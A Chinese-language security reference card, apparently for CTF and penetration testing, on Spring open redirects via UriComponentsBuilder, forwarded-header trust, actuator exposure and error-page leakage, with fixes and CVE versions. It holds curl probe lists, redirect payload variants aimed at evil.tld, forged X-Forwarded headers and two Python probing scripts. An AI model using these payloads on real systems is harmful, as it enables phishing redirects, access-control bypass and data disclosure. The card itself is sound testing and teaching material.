---
title: Spring URI 构造、转发头与错误页（UriComponentsBuilder 开放重定向 / X-Forwarded-Prefix / Whitelabel）
categories: ["web"]
topics: ["UriComponentsBuilder", "开放重定向", "ForwardedHeaderFilter", "X-Forwarded-Prefix", "context-path 错位", "Whitelabel 错误页"]
signals: ["redirect=", "X-Forwarded-Prefix", "server.forward-headers-strategy", "Whitelabel Error Page", "include-stacktrace", "UriComponentsBuilder"]
load_when: 遇到 Spring 应用 302 跳转到外部域名、反向代理头部可控、错误页泄露堆栈、或 actuator 端点与 context-path 错位时
---

# Spring URI 构造、转发头与错误页

> **适用版本**：Spring Framework 5.3.x / 6.0.x / 6.1.x（CVE-2024-22243/22259/22262 影响面）、Spring Boot 2.7–3.x / 4.x、Tomcat 9/10/11（RemoteIpValve）、spring-boot-starter-hateoas 1.x/2.x/3.x
> **最后更新**：2026-12-06
> **覆盖**：`UriComponentsBuilder` 解析错位导致的开放重定向三连、转发头信任边界与 `X-Forwarded-Prefix` 路由错配、`context-path`/`management.server.base-path` 端点错位、Whitelabel 与 `server.error.include-*` 泄露、`/error` 转发链、HATEOAS `_links` 泄露
> **参考**：Spring 官方安全公告 CVE-2024-22243/22259/22262、Spring Framework Filters 文档、Spring Boot Embedded Web Servers 文档；路径匹配绕过细节见 `web-springboot-security-path-bypass.md`，通用重定向解析歧义见 `web-open-redirect-chains.md`

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：Spring 应用的 302/303 响应 `Location` 由请求参数拼出（`redirect`、`url`、`next`、`returnUrl`、`callback`），且响应头同时出现 `X-Application-Context` 或错误页含 `Whitelabel Error Page`。第二个信号：应答 JSON 里出现 `_links`、`page`、`_embedded`（HATEOAS / Spring Data REST），说明链接是服务端生成的，`Host` 头可污染。

5 分钟命令清单：

```bash
# 是否存在跳转参数
curl -si "http://t/login?redirect=/home" | grep -i '^location'
# @ 与双斜杠变异（校验方看到 a.com，浏览器去 b.com）
curl -si "http://t/login?redirect=https://a.com%40b.com/" | grep -i '^location'
curl -si "http://t/login?redirect=//b.com/" | grep -i '^location'
# 反斜杠与制表符（部分解析器把 \ 当 /）
curl -si "http://t/login?redirect=https://a.com%5C@b.com" | grep -i '^location'
# X-Forwarded-Prefix 是否被信任（看是否变成 /admin 路由）
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Forwarded-Prefix: /admin' "http://t/login"
# X-Forwarded-Host 是否污染 HATEOAS 链接
curl -s "http://t/api" -H 'X-Forwarded-Host: evil.tld' -H 'Accept: application/json' | head -c 400
# Whitelabel / 错误属性
curl -si "http://t/nonexist-$(date +%s)" | head -20
curl -s "http://t/nonexist-$(date +%s)?trace=true" | head -40
curl -s "http://t/nonexist?message=true" -H 'Accept: application/json' | head -c 300
# 配置暴露探测
curl -s "http://t/actuator/env/spring.mvc.pathmatch.matching-strategy" | head -c 300
```

现象→推断：

| 现象 | 推断 |
| --- | --- |
| `Location` 跟随 `redirect=` 原值 | 直接拼接，无校验，即开放重定向 |
| `redirect=https://a.com%40b.com` 变成 `Location: https://b.com` | 走了 `UriComponentsBuilder.parse` 类解析，属 CVE-2024-22243 家族特征 |
| 与 cookie 一起带回 `X-Forwarded-Prefix` 后 `/admin` 可访问 | 代理头被信任，路由前缀错配 |
| `/nonexist` 返回 HTML 含 `Whitelabel Error Page` | 默认错误页开启，`server.error.whitelabel.enabled=true` |
| `?trace=true` 后页面出现 `at org.springframework...` | `include-stacktrace` 被设为 `ON_PARAM` 或 `ALWAYS` |
| `/error` 直接返回 JSON `{timestamp,status,error,path}` | `BasicErrorController` 生效，多为 Boot 2.x 及以后默认 |
| `_links.self.href` 为 `http://evil.tld/...` | 链接基于请求 Host 生成，`X-Forwarded-Host` 未过滤 |

## 核心知识点

### 1. `UriComponentsBuilder` 的「校验 host ≠ 实际跳转 host」

CVE-2024-22243 / CVE-2024-22259 / CVE-2024-22262 是同一模式的连续三次报告：应用用 `UriComponentsBuilder` 解析外部可控 URL（如 query 参数），再对解析后的 host 做白名单校验，然后拿着**原字符串**去跳转/请求。官方描述（CVE-2024-22262）：使用 `UriComponentsBuilder` 解析外部提供的 URL 并执行 host 校验的应用，可能遭受 open redirect（CWE-601）或 SSRF。

修复版本：

| CVE | 修复版本（5.3.x / 6.0.x / 6.1.x） |
| --- | --- |
| CVE-2024-22243 | 5.3.32 / 6.0.17 / 6.1.4 |
| CVE-2024-22259 | 5.3.33 / 6.0.18 / 6.1.5 |
| CVE-2024-22262 | 5.3.34 / 6.0.19 / 6.1.6 |

CVE-2024-22262 公布的受影响区间为 `<5.3.34`、`6.0.0–6.0.19`、`6.1.0–6.1.6`。前两次修复不彻底，第三次才收敛，说明**判定歧义点不止一个**：`@`（userinfo 分隔）、`\`（部分解析器归一化为 `/`）、`//`（authority 起止）、`?`（authority 与 query 边界）、以及 scheme 大小写/缺省。典型脆弱写法：

```java
String url = request.getParameter("redirect");
UriComponents uc = UriComponentsBuilder.fromUriString(url).build();
if (ALLOWED.contains(uc.getHost())) {      // 校验的是解析结果
    response.sendRedirect(url);            // 跳转的是原始字符串
}
```

修法只有一条：**校验对象与实际使用对象必须是同一个规范化结果**（`uc.toUriString()` 或 `URI.equals`）。

### 2. 转发头的信任边界

Spring 侧三种实现：

- `ForwardedHeaderFilter`（Servlet）/ `ForwardedHeaderTransformer`（WebFlux）：包装请求使 `getScheme/getServerName/getServerPort/getRemoteAddr` 反映 `Forwarded`/`X-Forwarded-*`，并**移除这些头**避免二次影响。必须排在 `RequestContextFilter` 之前，注册时要额外加 `DispatcherType.ASYNC` 与 `DispatcherType.ERROR`。
- Boot 3.x 开关 `server.forward-headers-strategy`：`NONE` / `NATIVE`（交给容器，如 Tomcat `RemoteIpValve`）/ `FRAMEWORK`（装 `ForwardedHeaderFilter`）。默认在支持 Cloud 平台且检测到时才为 `NATIVE`，其它场景为 `NONE`（Boot 4.x 改名为 `server.request.header.forwarded.strategy`，取值 `none`/`web-server`/`framework`，官方原文：非云平台默认 `none`）。
- `ForwardedHeaderFilter` 的 `removeOnly` 模式：只删头、不使用，是「反向代理已在边缘清洗」时的正确姿势。

`X-Forwarded-Prefix` 是**默认忽略**的：Boot 4 文档原文「By default, "X-Forwarded-Prefix" headers are ignored」，要开需 `server.request.header.forwarded.use-prefix=true`。一旦开启，`request.getContextPath()` 会变成头部内容——这直接改变安全规则看到的路径：

```text
X-Forwarded-Prefix: /admin
请求 /login  -> 容器内仍映射到 /login
但 getContextPath()=/admin，安全链按 /admin/login 判定
```

结果分两种：规则写 `requestMatchers("/admin/**").hasRole("ADMIN")` 时普通请求被判进 `/admin` 规则；规则写 `permitAll("/login")` 而实际路径被前缀成 `/admin/login` 时放行失效。任何用 `getContextPath()` 拼签名/拼 SQL 的代码也会被污染。

### 3. `context-path` 与 `management.server.base-path` 的端点错位

- `server.servlet.context-path`（默认 `/`）：应用与 actuator 共用时，端点路径是 `context-path + /actuator + endpoint`。
- `management.server.base-path`：**仅在管理端口与主端口不同时生效**的管理上下文路径；`management.endpoints.web.base-path`（默认 `/actuator`）是端点前缀。两者叠加后实际为 `management.server.base-path + management.endpoints.web.base-path + /endpoint`。
- 常见错位：应用 `context-path=/app` 而管理端口独立时，actuator 出现在 `http://host:8081/actuator/**`——网关、WAF、Security 链只覆盖 `:8080/app/**`，端点裸奔。

### 4. Whitelabel 错误页与 `server.error.include-*`

Boot 3.5 源码 `ErrorProperties` 的默认值（可直接对号入座）：

```java
@Value("${error.path:/error}") private String path = "/error";
private IncludeAttribute includeStacktrace = IncludeAttribute.NEVER;
private IncludeAttribute includeMessage   = IncludeAttribute.NEVER;
private IncludeAttribute includeBindingErrors = IncludeAttribute.NEVER;
private IncludeAttribute includePath      = IncludeAttribute.ALWAYS;
private boolean includeException;                     // 缺省 false
// Whitelabel { private boolean enabled = true; }
```

`IncludeAttribute` = `NEVER` / `ALWAYS` / `ON_PARAM`，`ON_PARAM` 的语义是「请求参数值不等于 `false` 时附加」，所以 `?trace=true`、`?message=true`、`?errors=true` 都能打开对应字段；`server.error.whitelabel.enabled=true` 时 HTML 请求拿到 `Whitelabel Error Page`，`Accept: application/json` 走 `BasicErrorController` 返回 `{timestamp,status,error,path}`。

### 5. `/error` 转发链与 Accept 协商

未捕获异常 → 容器错误分派（`DispatcherType.ERROR`）→ `BasicErrorController`（Boot）或 `DefaultHandlerExceptionResolver`/`@ControllerAdvice`（Framework）→ 渲染 whitelabel 视图或 JSON。要点：

- `error.path` 可改，改为 `error.path=/err` 时旧的扫描规则全失效。
- 错误分派属于 `ERROR` dispatch，只映射 `REQUEST` 的过滤器不生效——这也是 `ForwardedHeaderFilter` 必须显式加 `DispatcherType.ERROR` 的原因。
- 错误页会回显 `path`（默认 `ALWAYS`），可用来确认请求是否经过代理改写。

### 6. `path_pattern_parser` 下的 `/**` 语义

Boot 2.6+ 默认 `spring.mvc.pathmatch.matching-strategy=path_pattern_parser`。`PathPattern` 中 `/**` 匹配剩余任意段（含零段），`{*path}` 捕获剩余路径。与 `AntPathMatcher` 的差异会改变「哪个 handler 接手」，进而改变「哪条 Security 规则生效」；绕过矩阵见 `web-springboot-security-path-bypass.md`，本卡只取结论：错误页与 `/error` 映射同样受该策略影响。

### 7. HATEOAS `_links` 信息泄露

`spring-boot-starter-hateoas` 让 `EntityModel`/`CollectionModel` 自动生成 `self`/`next` 链接，基址来自请求（`ServletUriComponentsBuilder.fromCurrentRequest()`）。若 `X-Forwarded-Host`/`X-Forwarded-Prefix` 未清洗，链接会被改写成攻击者域名——用于钓鱼、缓存投毒；同时 `_links` 会暴露内部路径与未公开端点。

## 攻击链与解题流程

### Step 1 找跳转参数并验证是否可控

**目的**：确认 `Location` 是否由外部输入决定。

**命令**：

```bash
for p in redirect url next returnUrl callback continue r; do
  loc=$(curl -si "http://t/login?$p=https://evil.tld/" | grep -i '^location' | tr -d '\r')
  echo "$p -> $loc"
done
```

**失败分支**：全部回 `Location: /login` → 参数名不对或走白名单规范化，转 Step 2 用变体矩阵找歧义。

### Step 2 用变体矩阵区分「解析器」与「校验器」

**目的**：判断代码是否调用了 `UriComponentsBuilder`/`URI.create` 这类宽松解析。

**命令**：

```bash
b='https://evil.tld/'
for v in "$b%40trusted.com" "//evil.tld/" "https:%5Cevil.tld" "https:/%5C/evil.tld" "$b%09@trusted.com" "https://trusted.com@evil.tld/"; do
  printf '%-32s -> ' "$v"; curl -si "http://t/login?redirect=$v" | grep -i '^location' | tr -d '\r'
done
```

**失败分支**：所有变体都 302 到白名单域 → 可能真做了规范化（`uc.toUriString()` 后校验），转 Step 4 找转发头污染面。

### Step 3 版本面确认（是否需要打 CVE 家族）

**目的**：确定目标 Spring 版本是否落在受影响区间。

**命令**：

```bash
curl -s "http://t/actuator/info" | head -c 300
curl -si "http://t/" | grep -iE 'x-application-context|server:' | head -3
```

**失败分支**：拿不到版本 → 用 `/_error` 差异、Jackson 版本错误信息、`WebMvc` 报错措辞推断大版本（6.0 vs 6.1 报错文本不同），或直接对 Step 2 全矩阵下注。

### Step 4 转发头污染：路由前缀与链接基址

**目的**：验证代理头是否被信任，制造路径错配或链接注入。

**命令**：

```bash
curl -si -H 'X-Forwarded-Prefix: /admin' "http://t/login" | head -20
curl -s -H 'X-Forwarded-Prefix: /admin' -H 'X-Forwarded-Host: evil.tld' \
     -H 'Accept: application/json' "http://t/api/orders" | head -c 500
curl -si -H 'X-Forwarded-Host: evil.tld' -H 'X-Forwarded-Proto: https' "http://t/login" | grep -i '^location'
```

**失败分支**：`X-Forwarded-Prefix` 无效（默认行为，需显式开启）、`_links` 未变 → 无此面，转 Step 5。

### Step 5 错误页与端点错位收割

**目的**：把信息泄露升级为可利用事实（版本、SQL、内部路径、绕过的 actuator）。

**命令**：

```bash
curl -si "http://t/orders/9999999999999999999999?trace=true" | grep -iE 'at org.springframework|java\.lang|Caused by' | head
curl -s "http://t:8081/actuator/env" | head -c 400          # 管理端口独立时的裸奔面
curl -s "http://t/actuator/mappings" | head -c 400
curl -s "http://t/api" -H 'Accept: application/hal+json' | grep -o '"_links"' | head -1
```

**失败分支**：`include-*` 全为 `NEVER` 且管理端口不可达 → 放弃信息泄露路径，回到 Step 2 的开放重定向组合（如 OAuth `redirect_uri` 白名单绕过）。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `https://trusted.com@evil.tld` | 校验用 `getHost()`，跳转用原串 | userinfo 让 host 显示为 trusted，浏览器实际去 evil |
| `https://evil.tld%40trusted.com` | 同上的编码版本 | 部分解析器在解码后才做 host 判定 |
| `//evil.tld` | 协议相对 URL 直拼进 `Location` | 浏览器沿用当前 scheme，最省事的一类 |
| `https:\evil.tld`/`%5C` | 解析器把 `\` 归为 `/` | `UriComponentsBuilder` 与浏览器归一化不一致 |
| `X-Forwarded-Host` 污染 | 应用信任转发头 | 302 与 HATEOAS 链接都变成攻击者域 |
| `X-Forwarded-Prefix` 路由错配 | 开启 `use-prefix` | `getContextPath()` 被改写，Security 路径判定错位 |
| `X-Forwarded-Proto: https` 降级欺骗 | 应用以 proto 决定 cookie `Secure`/跳转 | 引导 https→http 泄露或无限跳转 |
| `?trace=true` 打开堆栈 | `include-stacktrace=ON_PARAM` | 配合类型转换异常拿到版本与内部类名 |
| `Accept: application/json` 换错误体 | BasicErrorController | JSON 含 `trace`、`message` 时直接读堆栈 |
| `management.server.port` 分离 | 管理端口未纳入防护 | actuator 在独立端口裸奔 |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 8.x | 手工验证 `Location` 与转发头 | 用 `-i` 读原始头，`tr -d '\r'` 去回车 |
| Python | 3.10+ | 变体矩阵自动化 | 标准库 urllib 足够 |
| requests | 2.31+ | 需会话/cookie 的场景 | 关闭自动跟随，读 `r.headers['Location']` |
| jq | 1.7+ | 解析 actuator/HATEOAS JSON | `_links` 提取 |

脚本一：重定向变体矩阵（判定解析器类型）：

```python
import sys, urllib.parse, http.client

HOST = sys.argv[1]            # 127.0.0.1:8080
PATH = sys.argv[2]            # /login?redirect=
CANDS = [
 "https://evil.tld/",
 "//evil.tld/",
 "https://trusted.com@evil.tld/",
 "https://evil.tld%40trusted.com",
 "https:/%5C/evil.tld",
 "https:\\evil.tld",
]
for c in CANDS:
    conn = http.client.HTTPConnection(HOST, timeout=6)
    conn.request("GET", PATH + urllib.parse.quote(c, safe=":/?=@\\.%&"))
    r = conn.getresponse()
    loc = r.getheader("Location") or "-"
    print("%-34r %-4s %s" % (c, r.status, loc))
    conn.close()
```

脚本二：转发头信任探测（前缀/主机/协议）：

```python
import sys, http.client

HOST, PATH = sys.argv[1], sys.argv[2]
CASES = [
 {"X-Forwarded-Prefix": "/admin"},
 {"X-Forwarded-Host": "evil.tld"},
 {"X-Forwarded-Proto": "https"},
 {"Forwarded": "for=127.0.0.1;host=evil.tld;proto=https"},
]
for h in CASES:
    conn = http.client.HTTPConnection(HOST, timeout=6)
    conn.request("GET", PATH, headers={**h, "Accept": "application/json"})
    r = conn.getresponse()
    body = r.read(300).decode("utf-8", "replace").replace("\n", " ")
    print(list(h.items())[0], r.status, body[:160])
    conn.close()
```

判定要点：同一请求只加一个头，比较 `Location`/`_links`/状态码差异；`X-Forwarded-For: 127.0.0.1` 若让 `/admin` 从 403 变 200，说明 IP 白名单直接吃该头。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只测 `//evil.tld` | 被过滤就以为安全 | 跑完整变体矩阵，逐条看 `Location` 原文 |
| 把 302 当成功即收工 | 跳到的是 `/login?redirect=...` | `Location` 必须完全落在外部域且不带二次参数 |
| 未区分元件/跳转对象 | 以为打了 CVE-2024-22243 就是任意 URL | 只有「校验解析结果 + 使用原串」的代码可打 |
| 版本判断靠错误页样式 | Whitelabel 样式在各版本几乎一致 | 用 `actuator/env`、报错措辞或依赖清单确认 |
| 误以为 `X-Forwarded-Prefix` 默认生效 | 发头后毫无变化 | Boot 4 默认忽略，需 `use-prefix=true`；Boot 3 需框架侧开启 |
| 忽略 `DispatcherType` | `ForwardedHeaderFilter` 对 `/error` 无效 | 看错误分派下的 proto/host 是否还原 |
| 只开 `?trace` 就断言无泄露 | 属性是 `include-stacktrace=ON_PARAM` 时才生效 | 同时试 `?message=true`、`?errors=true`、`Accept: application/json` |
| 把 `_links` 回显当 SSRF | 实际只是字符串回显 | 需配合客户端跟随或缓存投毒场景 |
| 忘记管理端口 | 主端口加固后发现 8081 裸奔 | `management.server.port`/`base-path` 全量扫描 |

## 进阶方向

- Spring Security `DefaultRedirectStrategy`/`SimpleUrlAuthenticationSuccessHandler` 的 `redirectStrategy` 是否自实现白名单（常见错误点）。
- OAuth2 客户端 `redirect_uri` 白名单与 `UriComponentsBuilder` 的组合绕过（授权码劫持）。
- 结合 `web-springboot-security-path-bypass.md`：把前缀改写与本卡矩阵联合，构造「校验路径 ≠ 实际路径」。
- 检测侧：对 `Location` 含非常量域、`X-Forwarded-*` 直连入站的请求做告警。

## 参考来源

- [Spring 安全公告 CVE-2024-22243](https://spring.io/security/cve-2024-22243)（访问于 2026-12-06）
- [Spring 安全公告 CVE-2024-22259](https://spring.io/security/cve-2024-22259)（访问于 2026-12-06）
- [Spring 安全公告 CVE-2024-22262](https://spring.io/security/cve-2024-22262)（访问于 2026-12-06）
- [Spring Framework：Filters（Forwarded Headers / ForwardedHeaderFilter）](https://docs.spring.io/spring-framework/reference/web/webmvc/filters.html)（访问于 2026-12-06）
- [Spring Boot：Embedded Web Servers（转发头与 X-Forwarded-Prefix）](https://docs.spring.io/spring-boot/how-to/webserver.html)（访问于 2026-12-06）
- [Spring Boot：Common Application Properties（server.error.*）](https://docs.spring.io/spring-boot/appendix/application-properties/index.html)（访问于 2026-12-06）
- [Spring Boot：Spring HATEOAS 支持](https://docs.spring.io/spring-boot/reference/web/spring-hateoas.html)（访问于 2026-12-06）
- [CWE-601: URL Redirection to Untrusted Site](https://cwe.mitre.org/data/definitions/601.html)（访问于 2026-12-06）
- [OWASP WSTG：Testing for Open Redirect](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/04-Testing_for_Client-side_URL_Redirect)（访问于 2026-12-06）
